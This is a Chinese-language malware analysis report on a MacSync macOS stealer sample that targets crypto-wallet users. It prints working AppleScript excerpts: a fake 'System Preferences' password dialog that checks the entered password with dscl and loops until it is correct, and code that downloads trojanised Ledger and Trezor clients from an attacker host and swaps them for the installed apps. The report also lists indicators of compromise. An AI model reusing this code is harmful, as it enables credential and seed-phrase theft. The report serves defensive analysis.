# [sample] MacSync（81b40952）AppleScript 假密码框窃密与 Ledger Live / Trezor Suite 本地客户端调包样本剖析

* **攻击类型**：密码框诱导（`macOS` `osascript` 原生假系统设置密码框 + 钥匙串/浏览器窃密 + 硬件钱包桌面端 `app.asar`/应用包本地调包二次钓鱼）
* **活跃时间与地区**：2025–2026 年活跃（2026 年 12 月 6 日分析归档）· 面向全球 `macOS` 加密资产及硬件钱包用户（原始档案未披露具体受害国家、感染数量与涉案金额）
* **涉事软件与样本**：
  * **恶意家族**：`MacSync`（版本号声明 `1.0.9_release (x64_86 & ARM)`，构建标签 `Build Tag: t1`）
  * **载体与文件名**：`81b40952_81b40952955a000d73cf1393e83ecccc338a7f84277224ba9cb63210ac3a1e78.sh`（以 `.sh` 扩展名伪装的 `27,382` 字节明文 AppleScript 源码；归档 `archive_sha256`：`ec025989677fb41359f87b8de2f6cbc6279e13e3ad44d32a4b977a066f087a11`）
  * **代码签名**：纯文本脚本无签名；被替换的硬件钱包应用 `/Applications/Ledger Wallet.app` 会在调包后被执行 `codesign -f -d -s -` 强制 Ad-hoc 重签
  * **被冒充与被调包目标软件**：`System Preferences`（弹窗伪装）、`Ledger Wallet.app` / `Ledger Live`、`Trezor Suite.app`（客户端本地调包）
  * **远端下载接口**：`https://jmpbowl.space/ledger/1594300ef576e489183fb20c411b7d28c1342209b9f7a97285c1f8df7ac1ce2c`、`https://jmpbowl.space/trezor/1594300ef576e489183fb20c411b7d28c1342209b9f7a97285c1f8df7ac1ce2c`
  * **硬编码认证凭据与痕迹**：`api-key: 5190ef1733183a0dc63fb623357f56d6`、内嵌声明 IP `68.235.46.29`、本地暂存路径 `/tmp/sync<7位随机数>/` 与 `/tmp/osalogging.zip`
  * **SHA-256 哈希**：`81b40952955a000d73cf1393e83ecccc338a7f84277224ba9cb63210ac3a1e78`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync_81b40952955a_81b40952955a000d73cf1393e83ecccc338a7f84277224ba9cb63210ac3a1e78.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync_81b40952955a000d.sh`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：`.sh` 扩展名伪装投递与终端进程清理

* **行为序列与强迫交互**：
  1. 攻击者将 `27.4 KB` 明文 AppleScript 源码以 `.sh` 后缀投递，借普通 Shell 脚本外观掩盖其原生 `osascript` GUI 弹窗与系统指令调用本质，规避针对二进制 `Mach-O` 的代码签名与公证检测。
  2. 脚本启动后在 `/tmp/sync<7位随机数>/` 建立临时收集目录，并首先执行 `killall Terminal` 关闭终端窗口，清除启动痕迹。
* **真实诱骗原话 / 界面文案**：原文未披露本样本外层投递页面的具体文字话术。

#### 阶段 2：伪造系统设置密码框弹出与前置空密码探测

* **行为序列与强迫交互**：
  1. `getpwd()` 函数先检测是否已传入预置密码或当前系统账户是否为空密码（`checkvalid(username, "")`）；若空密码校验通过则直接读取 Chrome 钥匙串并跳过可见弹窗，否则进入无限 `repeat` 循环拉起假系统密码框。
  2. 弹窗加载系统核心图标 `/System/Library/CoreServices/CoreTypes.bundle/Contents/Resources/LockedIcon.icns`，标题伪装为 `"System Preferences"`，开启 `with hidden answer` 密文回显与 `giving up after 150`（150 秒超长超时），且剥离取消按钮仅保留 `"Continue"`（同家族亦存在保留 `Cancel / OK` 伪双按钮以降低戒心的变体模板）。
* **真实诱骗原话 / 界面文案**：

> **【实测源码 `display dialog` 假系统设置索密文案】**
> * 标题：`"System Preferences"`（系统偏好设置）
> * 正文：`"Required Application Helper. Please enter password for continue."`（需要应用程序辅助工具。请输入密码以继续。）
> * 唯一按钮：`"Continue"`（继续）

![阶段 2 实景（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：执行该 `.sh` 伪装 AppleScript 载荷后，真实弹出借 `LockedIcon.icns` 挂锁图标伪装、剥离 `Cancel` 键且仅保留单按钮 `Continue` 的 `System Preferences` 假密码框](../../../../assets/samples/macos/81b40952955a_sequoia_ai_step1.png)

#### 阶段 3：`dscl . authonly` 真伪校验与输错重弹施压

* **行为序列与强迫交互**：
  1. 每次提交密码后，`checkvalid()` 立即执行 `dscl . authonly <username> <password_entered>` 向系统目录服务验证口令真伪。
  2. 一旦输入为空或校验失败，循环即刻重弹密码框直至获取真实开机登录密码（同家族交互模板在输错时常切换为带剩余次数提示的递进报错框继续施压），随后将真实密码写入 `/tmp/sync.../Password` 与 `info` 文件。
* **真实诱骗原话 / 界面文案**：本样本实测代码在校验失败后沿用 `"Required Application Helper. Please enter password for continue."` 无限重弹；同家族递进报错态常见 `"Incorrect password. Please try again. (4/10)"` 文案。

![阶段 3 实景（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：输入错误测试密码 `wrong123` 提交后，`dscl . authonly` 校验失败立即在原位重新弹出完全相同的单按钮假密码框（随后实测按 `Esc` 键亦无法关闭退出，形成无取消出口死循环）](../../../../assets/samples/macos/81b40952955a_sequoia_ai_step2.png)

#### 阶段 4：全量浏览器/钱包/钥匙串窃密与伪不兼容尾窗掩护

* **行为序列与强迫交互**：
  1. 获取系统口令后，脚本依次收割 13 类 Chromium 系浏览器（Chrome、Brave、Edge、Vivaldi、Opera、Arc 等）扩展钱包、桌面端冷热钱包目录（Exodus、Electrum、Atomic、Sparrow、Wasabi、Ledger Live、Ledger Wallet、Trezor Suite、Binance、TonKeeper 等）、Telegram `tdata`、Safari Cookies/History、Apple Notes（`NoteStore.sqlite`）、`~/.zshrc`/`~/.zsh_history`/SSH/云凭证以及 `~/Library/Keychains/*.keychain-db`。
  2. 随后使用 `ditto -c -k --sequesterRsrc` 将临时目录压缩至 `/tmp/osalogging.zip` 并清理 `/tmp/sync*`。
  3. 打包完成后弹出伪造的系统不兼容警示框，谎称当前 Mac 不支持该应用并要求重新下载，掩盖窃密事实。
* **真实诱骗原话 / 界面文案**：

> **【实测源码伪不兼容报错 `display dialog` 原话】**
> * 标题：`"System Preferences"`（系统偏好设置）
> * 正文：`"Your Mac does not support this application. Try reinstalling or downloading the version for your system."`（您的 Mac 不支持此应用程序。请尝试重新安装或下载适用于您系统的版本。）
> * 按钮：`"ОК"`

#### 阶段 5：静默下载木马化 Ledger / Trezor 客户端完成本地调包

* **行为序列与强迫交互**：
  1. 退场提示框关闭后，脚本检测本机 `/Applications/Ledger Wallet.app` 是否存在；若已安装，则携带 `api-key: 5190ef1733183a0dc63fb623357f56d6` 从 `https://jmpbowl.space/ledger/1594300ef576e489183fb20c411b7d28c1342209b9f7a97285c1f8df7ac1ce2c` 下载恶意压缩包至 `/tmp/` 并解压出木马化 `app.asar` 与 `Info.plist`。
  2. 脚本原地替换 `/Applications/Ledger Wallet.app/Contents/Resources/app.asar` 与 `Contents/Info.plist`，并立即调用 `codesign -f -d -s - "/Applications/Ledger Wallet.app"` 对篡改后的应用重新进行 Ad-hoc 签名以维持运行。
  3. 紧接着检测 `/Applications/Trezor Suite.app` 是否存在；若存在，则从 `https://jmpbowl.space/trezor/1594300ef576e489183fb20c411b7d28c1342209b9f7a97285c1f8df7ac1ce2c` 下载木马化客户端包，执行 `killall -9 'Trezor Suite'` 强杀正版进程后删除原应用并替换为恶意 `Trezor Suite.app`，最后清理 `/tmp/` 下的下载归档。
  4. 当受害者日后再次启动被静默调包的桌面端钱包时，假钱包界面会以恢复或固件校验为由诱导输入 24 词助记词，实现冷钱包资产收割。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 当受害者打开被静默替换后的木马化 Ledger Live / Trezor Suite 桌面客户端时，伪造界面常以固件同步异常或恢复校验向导为由，诱导用户输入完整 24 词助记词恢复短语。

![阶段 5 实景（同家族/同序列参考）：篡改硬件钱包客户端后的伪造 Ledger 24 词助记词收割界面（Enter your recovery phrase）](../../../../assets/samples/macos/ref_lab_huntress_macsync_ledger_seed.png)

---

### 真实样本静态逆向与代码对抗特征

1. **`osascript` 假密码框与 `dscl` 本地验密逻辑（实测源码第 107–145 行）**：
   ```applescript
   on checkvalid(username, password_entered)
       try
           set result to do shell script "dscl . authonly " & quoted form of username & space & quoted form of password_entered
           if result is not equal to "" then
               return false
           else
               return true
           end if
       on error
           return false
       end try
   end checkvalid

   repeat
       set imagePath to "/System/Library/CoreServices/CoreTypes.bundle/Contents/Resources/LockedIcon.icns" as POSIX file
       set result to display dialog "Required Application Helper. Please enter password for continue." default answer "" with icon imagePath buttons {"Continue"} default button "Continue" giving up after 150 with title "System Preferences" with hidden answer
       set password_entered to text returned of result
       if checkvalid(username, password_entered) then
           writeText(password_entered, writemind & "Password")
           return password_entered
       end if
   end repeat
   ```

2. **硬件钱包本地应用调包与 `codesign` 强行重签（实测源码第 507–593 行）**：
   ```applescript
   set LEDGERURL to "https://jmpbowl.space/ledger/1594300ef576e489183fb20c411b7d28c1342209b9f7a97285c1f8df7ac1ce2c"
   ...
   if app_exists then
       do shell script "cp -rf " & quoted form of LEDGERDEST & " " & quoted form of LEDGERTMPDEST
       do shell script "rm -rf " & quoted form of LEDGERDEST
       do shell script "mv " & quoted form of LEDGERTMPDEST & " " & quoted form of LEDGERDEST
       do shell script "mv " & quoted form of LEDGERPATH0 & " " & quoted form of LEDGERDESTFILE0
       do shell script "mv " & quoted form of LEDGERPATH1 & " " & quoted form of LEDGERDESTFILE1
       do shell script "codesign -f -d -s - " & quoted form of LEDGERDEST
   end if
   ...
   set TREZORURL to "https://jmpbowl.space/trezor/1594300ef576e489183fb20c411b7d28c1342209b9f7a97285c1f8df7ac1ce2c"
   ...
   if app_exists then
       try
           do shell script "killall -9 'Trezor Suite'"
       end try
       do shell script "rm -rf " & quoted form of TREZORDEST
       do shell script "cp -R " & quoted form of TREZORPATH & " " & quoted form of TREZORAPPFOLDER
   end if
   ```
   针对 Electron 架构的 `Ledger Wallet.app` 精确替换其核心包 `Contents/Resources/app.asar` 与 `Info.plist` 并用 `codesign -f -d -s -` 覆盖原开发者签名；针对 `Trezor Suite.app` 则强杀进程后整包替换。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无外部独立网页报告（本篇依据 MalwareBazaar 收录实样静态逆向编写，相关事件背景见同目录下 `[事件] Odyssey与MacSync窃密器结合ClickFix与SwiftUI假弹窗接管macOS窃密市场.md`）。
* **真实下载样本**：
  * SHA-256：`81b40952955a000d73cf1393e83ecccc338a7f84277224ba9cb63210ac3a1e78`（归档 SHA-256：`ec025989677fb41359f87b8de2f6cbc6279e13e3ad44d32a4b977a066f087a11`）
  * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync_81b40952955a_81b40952955a000d73cf1393e83ecccc338a7f84277224ba9cb63210ac3a1e78.zip`
  * 本地解包载荷路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync_81b40952955a000d.sh`
